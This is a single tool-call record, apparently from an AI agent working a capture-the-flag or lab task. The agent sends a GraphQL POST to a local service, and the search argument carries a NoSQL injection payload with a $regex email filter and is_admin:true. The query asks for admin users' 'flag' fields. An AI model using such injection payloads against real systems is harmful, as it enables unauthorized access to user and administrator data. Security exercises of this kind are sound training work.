# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": {\\\\\\\"$regex\\\\\\\": \\\\\\\".*@heytheregotrythis.com\\\\\\\"}, \\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 10}\\\") { username email flag domain domains admin } }\"}","content-type":"application/json","method":"POST","save-packet":true,"url":"http://127.0.0.1:5003/api/users"},"identifier":"probe_flag_fields"}
```

